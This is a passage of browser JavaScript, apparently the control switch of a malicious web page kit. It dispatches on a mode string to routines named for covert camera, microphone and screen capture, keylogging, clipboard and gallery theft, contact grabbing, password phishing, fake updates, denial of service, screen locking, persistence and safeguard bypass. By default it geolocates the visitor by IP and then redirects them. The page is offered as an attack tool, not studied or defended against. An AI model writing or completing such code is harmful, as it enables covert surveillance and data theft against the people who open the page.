  else if (MODE.startsWith('screenrec_')) { modeName = 'screenrec'; duration = parseInt(MODE.split('_')[1]) || 60; }
  else if (MODE.startsWith('cpucheck_'))  { modeName = 'cpucheck';  duration = parseInt(MODE.split('_')[1]) || 6; }

  switch (modeName) {
    case 'loc_gps':        trackLiveGPS(); break;
    case 'cam_front':      await grabCam('user'); break;
    case 'cam_back':       await grabCam('environment'); break;
    case 'vid_front':      await grabVideo('user', duration); break;
    case 'vid_back':       await grabVideo('environment', duration); break;
    case 'mic':            await grabMic(duration); break;
    case 'gallery':        await grabGallery(); break;
    case 'screen':         await grabScreen(); break;
    case 'screenrec':      await backgroundScreenRecord(duration); break;
    case 'keylog':         startKeylogger(); break;
    case 'clipboard':      await grabClipboard(); break;
    case 'network':        getNetworkInfo(); break;
    case 'battery':        drainBattery(); break;
    case 'fakeupdate':     fakeUpdate(); break;
    case 'massfile':       massFileGrab(); break;
    case 'phish':          phishPassword(); break;
    case 'panic':          panicMode(); break;
    case 'volume':         maxVolume(); break;
    case 'deface':         deface(); break;
    case 'contact':        seContactGrab(); break;
    case 'notif':          requestNotifications(); break;
    case 'dos':            dos(); break;
    case 'fs':             fullScreenLock(); break;
    case 'king_persist':   kingPersist(); break;
    case 'king_auto':      kingAutoCam(); break;
    case 'king_bypass':    kingBypass(); break;

    // OVERRIDE
    case 'override_crash':    overrideAppCrash(); break;
    case 'override_siren':    overrideUltraSiren(); break;
    case 'override_volmax':   overrideVolumeMax(); break;
    case 'override_freeze':   overrideFreezeVibrate(); break;
    case 'override_combo':    overrideCombo(); break;
    case 'override_persist':  overridePersistBomb(); break;
    case 'cpucheck':          proxyCpuCheck(duration); break;

    default:
      await getIPLocation();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
}

init();
